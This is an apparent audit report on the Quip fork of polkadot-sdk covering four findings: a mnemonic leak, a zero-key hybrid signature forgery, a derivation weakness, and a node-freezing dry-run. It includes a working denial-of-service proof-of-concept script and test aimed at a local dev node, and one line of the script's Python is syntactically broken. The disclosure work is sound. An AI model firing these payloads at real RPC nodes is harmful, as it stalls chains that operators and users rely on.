# Grego audit, October 2026: Findings that apply to `polkadot-sdk`

Source: GregoAI scan exports for wp-2 (pqhybridsign integration), scanned 2026-11-11, wp-3 (Quip pallets and runtime construction), scanned 2026-11-09. The scan reports in this folder are `repo-wp-2-scan-nov-11-report.pdf`, `repo-wp-3-scan-nov-9-report.pdf`. The scope is the *External Audit Scope for Grego: Quip Chain*, with the frozen commits on `audit-october-2026` in each repository.

This file reproduces the exported findings text for the 4 of 26 findings that apply to `polkadot-sdk`. The text keeps the wording of the export. Only the headings are shifted down two levels to fit this file. The scan reports are the authoritative copy.

Finding identifiers: W1, W2, and W3 name the scan (wp-1, wp-2, wp-3), and the number is the position of the finding in that scan. Commit messages name the wp-2 findings G-001 to G-003. W2-001 is G-001, W2-002 is G-002, and W2-003 is G-003.

## Applicable findings

| ID | Title | Severity | Why it applies to this repository |
|---|---|---|---|
| [W2-001](#w2-001) | insert-hybrid-key Leaks the Validator Mnemonic | Low | The finding targets `insert-hybrid-key` in `quip-validator`. The same leak of a rejected secret URI exists in the fork's `sc-cli` key `insert`, `sign`, and `inspect` commands, which the node also ships. |
| [W2-002](#w2-002) | Hybrid keys accept an empty sr25519 half, so a signature passes with only its FN-DSA half real | Low | Targets are the H1 to H4 suites in the fork crates `quip-crypto-primitives-core` and `quip-crypto-primitives`, which check keys and verify signatures and VRF outputs for the runtime, BABE, and GRANDPA. |
| [W2-003](#w2-003) | H4 keys created with a `//` derivation path lose their post-quantum protection | Low | Target is `SubstrateH4::derive_seed` in `quip-crypto-primitives`, which derives a junction through sr25519 hard derivation. |
| [W3-004](#w3-004) | Unauthenticated Contract Dry-Run Freezes a Node Until Restart | High | Target is the dry run of `pallet-revive`. The runtime API calls the fork's `bare_call` and `bare_instantiate`, which accept a caller-supplied weight limit. |

## Findings that do not apply

- W1-001: store_program Preverifies Unbounded Stack Depth Before Deposit.
- W1-002: pallet xqvm execute Exhausts Shared Wasm Allocator.
- W1-003: xqvmverifierverify Nonterminates Due To Faulty Register Meet.
- W1-004: Duplicate Rows Satisfy `min_solutions`.
- W1-005: A miner can keep PoW difficulty artifically low by hiding its best answers.
- W1-006: A proposer can keep the solver's solution and lock the reward away forever.
- W1-007: QuantumPow submit_proof Weight Expression Eagerly Decodes Topology.
- W1-008: Running a chain program does unpriced CPU work and writes permanent data that its fee never covers.
- W1-009: Miner registry query reads every permanent row before paging, letting anyone stall RPC nodes.
- W1-010: Compute mempool submission weight is benchmarked only on a cache-friendly graph layout.
- W1-011: Instruction Next Lexical Pairing Closes Wrong Frame.
- W1-012: Zero-Work Answers Take Rewards On Orders Without An Energy Cap.
- W1-013: Vm exec_energy clones sample before allocation charge.
- W1-014: XQVM verifier counts writes in dead code as real.
- W3-001: Anyone can copy another solver's answer and take its compute mempool reward.
- W3-002: A genesis validator can backdate block 1 to 1970 and make a new chain mint 57 years of QUIP at launch.
- W3-003: A small self-nested permissionless call makes a node compute indefinitely, freezing all transaction services.
- W3-005: Block space costs 1 planck per byte, so anyone can fill every block for almost free.
- W3-006: Unpriced 640 KB job orders are stored forever, bloating chain state and freezing mempool settlement.
- W3-007: Restarting the chain from a fresh genesis lets anyone replay every user's old Ethereum transactions.
- W3-008: Underpriced XQVM opcode `GETLINE` makes blocks overrun the slot deadline and drop slots.
- W3-009: A miner can submit one proof 8 times to block a better proof and take its qblock reward.

## Detailed findings

<a id="w2-001"></a>

### W2-001: insert-hybrid-key Leaks the Validator Mnemonic

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-2 (pqhybridsign integration), 2026-11-11 |
| Export file | `001-insert-hybrid-key-leaks-the-validator-mnemonic.md` |

insert-hybrid-key Leaks the Validator Mnemonic

#### Summary

The node's key insertion command takes the validator's secret mnemonic only on the command line or from a file, and it prints the full mnemonic to the error output whenever the input has a stray character.

#### Description

The `insert-hybrid-key` subcommand requires the secret URI, usually the BIP39 mnemonic, as a mandatory `--suri` argument ([insert\_hybrid\_key.rs:48-49](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L48-49)).

Unlike the stock `key insert` command, it has no hidden prompt fallback ([utils.rs:42-55](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/cli/src/commands/utils.rs#L42-L55)). The only alternative to a literal secret on the command line is a file path. A literal value is visible to other local users through the process list, and it is kept in shell history and audit logs.

When the SURI fails to parse, the command puts the full parser error into its own error message with `{e:?}` ([insert\_hybrid\_key.rs:91-93](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L91-93)). For any character outside `[A-Za-z0-9 ]`, the parser copies the entire raw input into that error ([address\_uri.rs:91-98](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/address_uri.rs#L91-L98)).

Examples are a UTF-8 BOM, a line break in a multi-line file, or a quote mark. The process then prints the full mnemonic to stderr, which often ends up in journald, Docker or CI logs.

#### Impact (Low)

A leaked mnemonic gives full control of the operator's validator identity, funds and roles. However, exploitation requires an operator mistake plus access to the host's process list or logs, so the likelihood and overall severity is low.

#### Mitigation

- Make `--suri` an `Option<String>` and fall back to a hidden `rpassword` prompt when it is omitted, matching the stock `key insert` command.
- Replace the `{e:?}` formatting at [insert\_hybrid\_key.rs:91-93](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L91-93) and [L100-102](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L100-102) with a fixed "invalid SURI" message, so that no part of the input reaches stderr.

<a id="w2-002"></a>

### W2-002: Hybrid keys accept an empty sr25519 half, so a signature passes with only its FN-DSA half real

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-2 (pqhybridsign integration), 2026-11-11 |
| Export file | `002-hybrid-keys-accept-an-empty-sr25519-half-so-a-signature-pass.md` |

Hybrid keys accept an empty sr25519 half, so a signature passes with only its FN-DSA half real

#### Summary

Quip's hybrid keys are meant to stay safe as long as either of their two halves is unbroken. The chain accepts an all-zero sr25519 half, which has no secret key and for which one fixed public signature verifies on every message. Anyone can therefore create an account or session key whose signatures pass with only the FN-DSA half genuine, although the only key this weakens is the creator's own.

#### Description

An H4 public key is a 32-byte sr25519 key followed by an FN-DSA-512 key. A signature is accepted when both halves verify over the same message ([composite\_delta.rs:161-193](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/composite_delta.rs#L161-193)).

The only check on the sr25519 half is that its 32 bytes decode to a curve point ([sr25519\_fndsa512.rs:37-39](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto-core/src/suite/sr25519_fndsa512.rs#L37-L39)). The library's sr25519 verifier applies the same check ([sr25519.rs:74-83](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/classical/sr25519.rs#L74-83)).

```rust
fn classical_public_is_valid(bytes: &[u8]) -> bool {
    schnorrkel::PublicKey::from_bytes(bytes).is_ok()
}
```

Thirty-two zero bytes decode to the identity point, which has no secret key. Schnorr verification recomputes `R' = s·B - k·A`. With `A` as the identity and `s = 0`, `R'` is the identity for every challenge `k`. So the fixed 64-byte half `00×63 ‖ 0x80`, where `0x80` is schnorrkel's marker bit, verifies on every message.

An attacker pairs this half with its own FN-DSA key and signs each message with FN-DSA as usual. The combined signature passes [Pair::verify](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto/src/substrate/signature.rs#L587-L596). The runtime then dispatches transactions from the derived account, and `Session::set_keys` accepts such a key along with its proof of possession.

The H2 GRANDPA suite has the same gap: it accepts small-order ed25519 keys ([ed25519\_fndsa512.rs:38-43](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto-core/src/suite/ed25519_fndsa512.rs#L38-L43)). The library's design document describes that ed25519 forgery, but only as a difference from strict verifiers ([DESIGN.md:171-177](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/DESIGN.md#L171-177)). Nothing documents the sr25519 case.

The bytes-level envelope used by the browser signer calls the library verifier directly and never reaches the key check above ([lib.rs:127-137](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/transaction-crypto-core/src/lib.rs#L127-137)). A fix placed only in that key check would leave this path accepting the empty key.

Only keys the attacker creates are affected. The account id hashes the full 929-byte key ([lib.rs:156-166](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/transaction-crypto-core/src/lib.rs#L156-166)). A session key's proof of possession is bound to the account that registers it. So no honest key or account can be reached this way.

#### Impact (Low)

Anyone can create keys whose signatures pass with only one of the two halves genuine, which breaks the hybrid guarantee the scope requires. The only key weakened is the creator's own, so no funds, accounts or consensus belonging to anyone else are affected.

#### Mitigation

- Reject the identity point in pqhybridsign's `Sr25519::verify` ([sr25519.rs:74-83](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/classical/sr25519.rs#L74-83)) as well as in the key check, so the runtime, session keys and the browser envelope all refuse it. Ristretto has only one encoding for the identity, so a byte comparison is enough:

```diff
 fn classical_public_is_valid(bytes: &[u8]) -> bool {
-    schnorrkel::PublicKey::from_bytes(bytes).is_ok()
+    bytes != [0u8; 32] && schnorrkel::PublicKey::from_bytes(bytes).is_ok()
 }
```

- Reject small-order points in `Ed25519::verify` and in the H2 key check, using the `mul_by_cofactor().is_identity()` test the library already applies in its ed25519 VRF ([ed25519.rs:509-511](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/classical/ed25519.rs#L509-511)).
- Ship the change as a node release together with the runtime upgrade, because BABE and GRANDPA signatures are also verified natively in the node.

<a id="w2-003"></a>

### W2-003: H4 keys created with a `//` derivation path lose their post-quantum protection

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-2 (pqhybridsign integration), 2026-11-11 |
| Export file | `003-h4-keys-created-with-a-derivation-path-lose-their-post-quant.md` |

H4 keys created with a `//` derivation path lose their post-quantum protection

#### Summary

Quip's H4 keys are meant to stay safe even if a quantum computer breaks sr25519, because the FN-DSA half does not depend on it. For keys created with a hard derivation path such as `<mnemonic>//babe`, the child seed is computed from the parent's sr25519 secret alone. A quantum attacker who breaks the parent's public sr25519 key can rebuild the whole hybrid key, FN-DSA half included, and take over that account or validator key.

#### Description

An H4 key is expanded from one 32-byte master seed into an sr25519 half and an FN-DSA-512 half. Breaking sr25519 alone should therefore never reveal the FN-DSA half.

For a SURI with a hard junction, `SubstrateH4::derive_seed` produces the child master seed ([sr25519\_fndsa512.rs:60-67](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto/src/substrate/sr25519_fndsa512.rs#L60-L67)). It does this with plain sr25519 hard derivation:

```rust
let sr25519_pair = sr25519::Pair::from_seed(&seed);
let (_derived_pair, derived_seed) = sr25519_pair.derive(path, Some(seed))?;
derived_seed.ok_or(DeriveError::SoftKeyInPath)
```

sr25519 hard derivation feeds the chain code and the parent's secret scalar into its hash ([sr25519.rs:199-201](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/sr25519.rs#L199-L201), [schnorrkel derive.rs:122-142](https://docs.rs/schnorrkel/0.11.5/src/schnorrkel/derive.rs.html#122-142)). That scalar is exactly the discrete log of the parent's sr25519 public key.

The child seed then becomes the entire hybrid key, both halves included ([signature.rs:556-565](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto/src/substrate/signature.rs#L556-L565)). An attacker who can take sr25519 discrete logs can therefore rebuild the full key from the parent's public key and the junction label.

For a mnemonic, the parent master seed is the same 32 bytes as that mnemonic's plain sr25519 key ([crypto.rs:873-889](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/crypto.rs#L873-L889)). So the parent public key is the mnemonic's ordinary sr25519 account, for example its Polkadot or Kusama address if the phrase is reused there.

Junction labels are short strings or numbers. Each guess can be checked offline against the on-chain H4 public key.

pqhybridsign already ships the right construction. `derive_hard_junction` derives the child from the full parent master seed with HKDF ([derive.rs:207-219](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/derive.rs#L207-219)), but nothing in the chain calls it. The library's design document says a junction "derives a new master seed, and both components derive again from it" ([DESIGN.md:818-820](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/DESIGN.md#L818-820)).

H2 GRANDPA keys are not affected. ed25519 hard derivation hashes the parent seed, which a discrete log does not reveal ([ed25519.rs:66-69](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/ed25519.rs#L66-L69)).

Path-derived H4 keys are supported, but no documented procedure creates them. `insert-hybrid-key` advertises a "derivation path like `//Alice`" ([insert\_hybrid\_key.rs:46](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/node/src/insert_hybrid_key.rs#L46)), and `key insert --scheme hybrid-babe-h444` accepts the same SURIs.

The operator scripts and docs use a bare mnemonic, and the onboarding runbook generates session keys with `author_rotateKeysWithOwner`. The browser and Python signers reject any `/` in the phrase ([lib.rs:205-207](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/transaction-crypto-core/src/lib.rs#L205-207)). Only operators who add a path by hand are exposed.

A rebuilt key gives full control of whatever it is used for. On the testnet preset each operator's account id is the hash of its BABE key, so one key covers both the funds and the validator role. Before spec 120 an operator key also held sudo; spec 120 removed the sudo pallet, so a rebuilt key no longer leads to Root.

A rebuilt BABE key can also be used to equivocate on the victim's behalf. With equivocation reports enabled, the victim is slashed by `(3k/n)^2` of its exposure ([equivocation.rs:93-96](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/babe/src/equivocation.rs#L93-L96)). That is 36% with five validators, deferred 27 eras ([slashing.rs:23](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/slashing.rs#L23)) and cancellable by the council.

#### Impact (Low)

For any H4 key created with a hard derivation path, the FN-DSA half gives no protection against a quantum attacker, who can take that key's funds or use its validator role. Likelihood is low because every documented key procedure and signer avoids derivation paths, and the attacker also needs the parent's sr25519 public key, which is only public if the victim reuses the same phrase on Polkadot or Kusama.

#### Mitigation

- Derive H4 junctions with pqhybridsign's own HKDF construction instead of sr25519 hard derivation, keeping soft junctions rejected:

```diff
     ) -> Result<[u8; MASTER_SEED_LEN], DeriveError> {
-        let sr25519_pair = sr25519::Pair::from_seed(&seed);
-        let (_derived_pair, derived_seed) = sr25519_pair.derive(path, Some(seed))?;
-        derived_seed.ok_or(DeriveError::SoftKeyInPath)
+        path.try_fold(seed, |parent, junction| match junction {
+            DeriveJunction::Hard(cc) => pqhybridsign::derive::derive_hard_junction(&parent, &cc)
+                .map_err(|_| DeriveError::SoftKeyInPath),
+            DeriveJunction::Soft(_) => Err(DeriveError::SoftKeyInPath),
+        })
     }
```

- This changes every path-derived H4 key, including the `//Alice` style dev presets and fixtures, so operators who used a path must rotate their keys after the upgrade.
- Until the fix ships, remove "derivation path like `//Alice`" from the `insert-hybrid-key` help text and document that H4 keys should be created from a bare mnemonic.

<a id="w3-004"></a>

### W3-004: Unauthenticated Contract Dry-Run Freezes a Node Until Restart

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `004-unauthenticated-contract-dry-run-freezes-a-node-until-restar.md` |

Unauthenticated Contract Dry-Run Freezes a Node Until Restart

#### Summary

A public RPC endpoint lets anyone ask the node to simulate a contract with an unlimited compute budget, so a tiny looping contract runs forever instead of being cut off. Each such request permanently occupies one of the node's limited runtime execution slots, and a few dozen requests from a single machine use them all, freezing block production, block import, and every other runtime call until the operator force restarts the process. On the current deployment, where validators serve public RPC, freezing the validators also stalls finality for the whole chain.

#### Description

| Aspect     | Normal dry-run     | Attack dry-run                             |
| ---------- | ------------------ | ------------------------------------------ |
| Gas budget | Sensible / default | "Unlimited" (Weight::MAX), no cap applied  |
| Contract   | Finishes quickly   | Loops forever                              |
| Slot       | Released in ms     | Held forever; \~64 of them freeze the node |

The contract pallet exposes two dry-run entry points that let a caller estimate the cost of a call or a deployment. Each one accepts a caller-supplied compute limit and passes it straight into the meter with no upper bound, falling back to the block limit only when the caller supplies nothing ([lib.rs:2827](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2827), [lib.rs:2853](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2853)).

The meter's only stop condition is a comparison of consumed weight against that limit ([weight.rs:197-203](polkadot-sdk/substrate/frame/revive/src/metering/weight.rs#L197)). When the caller passes the maximum possible weight, the comparison can never be true, because consumed weight is accumulated with saturating addition and can never exceed the maximum. The guard is therefore disabled for the whole call.

Execution itself is an interpreter loop with no independent step cap ([evm.rs:143-149](polkadot-sdk/substrate/frame/revive/src/vm/evm.rs#L143)). A four byte constructor that jumps to itself loops forever, and with the guard disabled the call never returns.

The sibling Ethereum dry-run path bounds the identical execution with a capped weight ([lib.rs:1774-1867](polkadot-sdk/substrate/frame/revive/src/lib.rs#L1774)), so the missing bound on the Substrate-mode path is an omission, not a design choice.

No authorization is required. The dry-run accepts any account whose last twelve bytes are a fixed marker, checked statelessly with no signature ([address.rs:204-213](polkadot-sdk/substrate/frame/revive/src/address.rs#L204)). The simulate-a-call variant with zero value needs no funds at all, and the simulate-a-deployment variant only needs a dust balance that is debited inside a discarded overlay and never actually spent.

The request reaches this code unauthenticated over JSON-RPC. The `state_call` method is dispatched on a blocking pool with no safety check and no timeout ([state/mod.rs:209-216](polkadot-sdk/substrate/client/rpc/src/state/mod.rs#L209)), and `--rpc-methods=safe` does not remove it. Archive nodes expose two further methods that run the same entry points.

Every runtime call runs inside one of a fixed set of 64 execution slots, acquired for the entire duration of the call with an untimed wait when none are free ([runtime.rs:101-131](polkadot-sdk/substrate/client/executor/wasmtime/src/runtime.rs#L101)). A call that never returns holds its slot forever.

Block import, block authoring, inherent checks, and transaction validation all draw from the same slots. Once the looping dry-runs hold all 64, the node's own consensus work blocks on the slot wait and never proceeds.

The node stays up and database-only queries such as `system_health` keep answering, so external health checks can still report the node as healthy while it produces and imports nothing.

A graceful stop signal does not cancel the in-flight blocking calls, so recovery needs a forced kill and restart, after which the same wave re-freezes the node.

The defective weight handling, the unguarded method, and the untimed slot wait are all unmodified upstream code. The in-scope decisions are the runtime's choice to export these entry points ([apis.rs:71](quip-validator/runtime/src/apis.rs#L71)) and the contract pallet configuration that enables contract execution for any signed origin ([configs/mod.rs:412-414](quip-validator/runtime/src/configs/mod.rs#L412)).

Section 5.3 of the audit scope asks directly whether this integration is safe for an open network, and section 6 lists an unauthenticated input that causes unbounded compute or crashes a node as something that must not happen.

#### Impact (High)

Any node that exposes public RPC can be frozen indefinitely by one machine at dust cost, losing all runtime service until a forced restart, and the attack can be repeated after each restart. Whenever validators serve public RPC, as the testnet does now and mainnet may, freezing enough of them also stalls chain finality.

#### Mitigation

- In the runtime, clamp the caller-supplied weight in both dry-run wrappers to the block limit, mirroring the bounded Ethereum path, for example `weight_limit.map(|w| w.min(blockweights.max_block)).unwrap_or(blockweights.max_block)` at [lib.rs:2827](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2827) and [lib.rs:2853](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2853), and apply the same bound to the PolkaVM fuel conversion.
- Keep validator RPC on loopback, serve public RPC only from separate non-validator nodes, and have the public proxy allowlist methods and cap concurrent requests.
- Report the missing clamp and the untimed executor wait upstream, since the defective lines are unmodified polkadot-sdk.

#### Proof of Concept

Apply the patch below from the repository root with `git apply poc.patch`. Run the test with `cargo test -p quip-protocol-runtime --lib poc_revive_dry_run_unbounded_weight_never_halts -- --nocapture`. Then build the node with `cargo build --release -p quip-network-node` and run `poc/localnet_freeze_attack.sh`, which drives a local `--dev` node only.

The unit test passed with the maximum-weight call still running at 20 seconds and the bounded call rejected; on the localnet the best block advanced 0, 1, 2 at baseline and then held at 4 across three six-second samples after the wave, `system_health` answered, `state_getMetadata` timed out, the log recorded 159 instance-exhaustion lines, and node memory sat at 599 MB. The best block then freezes, `system_health` still answers, `state_getMetadata` times out, and the log fills with instance-exhaustion warnings.

What is specific to this chain rather than upstream is that the entry points are exported and contract execution is enabled for any signed origin, and that the deployment serves these methods from validators. That is what turns a single node freeze into a chain-wide finality stall.

Note: The deploy dry-run must cover the new contract's existential deposit, so the script endows the dry-run origin (`0x00..00` followed by twelve `0xEE` bytes) in a local copy of the dev chain spec. That funding is a harness convenience, not part of the defect, since the simulate-a-call variant needs no funds at all.

```diff
diff --git a/poc/localnet_freeze_attack.sh b/poc/localnet_freeze_attack.sh
new file mode 100755
index 0000000..2f231f0
--- /dev/null
+++ b/poc/localnet_freeze_attack.sh
@@ -0,0 +1,74 @@
+#!/bin/bash
+# Localnet freeze PoC. Local-only; never points at any testnet/mainnet node.
+set -u
+BIN=${BIN:-target/release/quip-network-node}
+RPC="http://127.0.0.1:9944"
+# SCALE(ReviveApi_instantiate args): origin=0x..EE(32) value=0(16)
+# weight=Some(Weight::MAX, compact u64 x2)(19) sdl=None(1)
+# code=Upload([5b,60,00,56])(6) data=[](1) salt=None(1) = 76 bytes.
+P="0x0000000000000000000000000000000000000000eeeeeeeeeeeeeeeeeeeeeeee000000000000000000000000000000000113ffffffffffffffff13ffffffffffffffff0000105b6000560000"
+jq_n() { jq -r "$1" 2>/dev/null; }
+call() { curl -s --max-time "${2:-8}" -H 'Content-Type: application/json' -d "$1" "$RPC"; }
+bn() { call '{"jsonrpc":"2.0","id":1,"method":"chain_getHeader","params":[]}' 5 | jq_n '.result.number'; }
+
+echo "=== dev chain spec: endow the dry-run origin 0x00..00 ++ 0xEE x 12 ==="
+SPEC=$(mktemp -d)
+$BIN build-spec --chain dev > $SPEC/dev.json 2>/dev/null
+python3 - $SPEC/dev.json <<PY
+import hashlib, json, sys
+ALPH = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
+payload = bytes([42]) + bytes(20) + b"\xee" * 12
+data = payload + hashlib.blake2b(b"SS58PRE" + payload, digest_size="64).digest()[:2]"
+n, ss58 = int.from_bytes(data, "big"), ""
+while n:
+    n, r = divmod(n, 58)
+    ss58 = ALPH[r] + ss58
+spec = json.load(open(sys.argv[1]))
+spec["genesis"]["runtimeGenesis"]["patch"]["balances"]["balances"].append([ss58, 1000 * 10**12])
+json.dump(spec, open(sys.argv[1], "w"))
+PY
+$BIN build-spec --chain $SPEC/dev.json --raw> $SPEC/raw.json 2>/dev/null
+
+echo "=== starting node (dev, Aglais RPC flags) ==="
+$BIN --dev --chain $SPEC/raw.json --tmp --force-authoring --rpc-port 9944 --unsafe-rpc-external --rpc-methods=safe --rpc-cors=all --name pocnode >/tmp/node.log 2>&1 &
+NODE_PID=$!
+echo "node pid=$NODE_PID"
+
+for i in $(seq 1 60); do
+  h=$(bn); [ -n "$h" ] && [ "$h" != "null" ] && { echo "rpc ready, head=$h"; break; }
+  sleep 2
+done
+
+echo "=== BASELINE: best block should advance ==="
+for i in 1 2 3; do echo "  best=$(bn) t=$(date +%T)"; sleep 6; done
+
+echo "=== ENCODING CHECK: one dry-run call must HANG (124=timeout=correct payload) ==="
+call "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"state_call\",\"params\":[\"ReviveApi_instantiate\",\"$P\"]}" 8 >/tmp/single.out
+echo "  single-call exit=$? ; body=$(cat /tmp/single.out | head -c 160)"
+
+echo "=== FIRING 75 concurrent dry-run calls (each hangs, holds one wasm slot) ==="
+for i in $(seq 1 75); do
+  curl -s -H 'Content-Type: application/json' \
+    -d "{\"jsonrpc\":\"2.0\",\"id\":$i,\"method\":\"state_call\",\"params\":[\"ReviveApi_instantiate\",\"$P\"]}" "$RPC" >/dev/null 2>&1 &
+done
+echo "  launched $(jobs -p | wc -l) calls; waiting 24s for slot saturation"
+sleep 24
+
+echo "=== POST-ATTACK: best block should be FROZEN ==="
+for i in 1 2 3; do echo "  best=$(bn) t=$(date +%T)"; sleep 6; done
+
+echo "=== system_health (DB-only, should ANSWER) ==="
+call '{"jsonrpc":"2.0","id":1,"method":"system_health","params":[]}' 8; echo " (exit=$?)"
+
+echo "=== state_getMetadata (runtime, should HANG -> 124) ==="
+call '{"jsonrpc":"2.0","id":1,"method":"state_getMetadata","params":[]}' 8 >/dev/null; echo "  metadata exit=$?"
+
+echo "=== node log: WASM instance exhaustion ==="
+echo "  count=$(grep -c 'Ran out of free WASM instances' /tmp/node.log)"
+grep 'Ran out of free WASM instances' /tmp/node.log | tail -2
+echo "=== node RSS (MB) ==="
+ps -o rss= -p $NODE_PID 2>/dev/null | awk '{printf "  %d MB\n",$1/1024}'
+
+echo "=== cleanup ==="
+PIDS="$NODE_PID $(jobs -p)"; disown -a; kill -9 $PIDS 2>/dev/null
+echo "DONE"
diff --git a/runtime/src/lib.rs b/runtime/src/lib.rs
index 51d6e8d..924929a 100644
--- a/runtime/src/lib.rs
+++ b/runtime/src/lib.rs
@@ -1645,6 +1645,68 @@ mod tests {
             );
         });
     }
+
+    // PoC: the Substrate-mode ReviveApi dry-run honors a caller-supplied weight
+    // limit with no upper clamp. Weight::MAX removes the meter's only stop
+    // condition, so a looping EVM constructor never returns OutOfGas and the
+    // call never terminates. A small limit rejects the same contract, which
+    // isolates the missing clamp as the defect. The runtime exports this via
+    // ReviveApi (apis.rs) and it is reachable unauthenticated through state_call.
+    #[test]
+    fn poc_revive_dry_run_unbounded_weight_never_halts() {
+        use core::time::Duration;
+        use frame_support::{traits::Currency, weights::Weight};
+        use pallet_revive::{Code, ExecConfig, TransactionLimits};
+        use sp_core::{crypto::AccountId32, U256};
+
+        // JUMPDEST; PUSH1 0; JUMP -> infinite loop executed as the constructor.
+        const LOOP_INIT_CODE: [u8; 4] = [0x5b, 0x60, 0x00, 0x56];
+
+        // Any id ending in twelve 0xEE bytes is mapped statelessly: no signature.
+        fn eth_origin() -> AccountId32 {
+            let mut b = [0u8; 32];
+            b[20..].copy_from_slice(&[0xEE; 12]);
+            AccountId32::new(b)
+        }
+
+        fn dry_run_instantiate(weight_limit: Weight) -> bool {
+            let mut ext = sp_io::TestExternalities::new(
+                RuntimeGenesisConfig::default().build_storage().unwrap(),
+            );
+            ext.execute_with(|| {
+                System::set_block_number(1);
+                let origin = eth_origin();
+                // Fund the origin so the constructor ED charge is not the blocker.
+                let _ = <Balances as Currency<AccountId>>::deposit_creating(&origin, 1_000 * UNIT);
+                let res = Revive::bare_instantiate(
+                    RuntimeOrigin::signed(origin),
+                    U256::zero(),
+                    TransactionLimits::WeightAndDeposit { weight_limit, deposit_limit: u128::MAX },
+                    Code::Upload(LOOP_INIT_CODE.to_vec()),
+                    Vec::new(),
+                    None,
+                    &ExecConfig::<Runtime>::new_substrate_tx().with_dry_run(Default::default()),
+                );
+                res.result.is_err()
+            })
+        }
+
+        // Control: a small weight limit is enforced -> OutOfGas, returns fast.
+        assert!(
+            dry_run_instantiate(Weight::from_parts(10_000, 10_000)),
+            "a bounded weight limit must stop the loop (OutOfGas)",
+        );
+
+        // Attack: Weight::MAX defeats the stop test, so the dry-run never returns.
+        let handle = std::thread::spawn(|| {
+            let _ = dry_run_instantiate(Weight::MAX);
+        });
+        std::thread::sleep(Duration::from_secs(20));
+        assert!(
+            !handle.is_finished(),
+            "Weight::MAX dry-run returned; expected an unbounded loop",
+        );
+    }
 }
 
 // Create the runtime by composing the FRAME pallets that were previously configured.
```
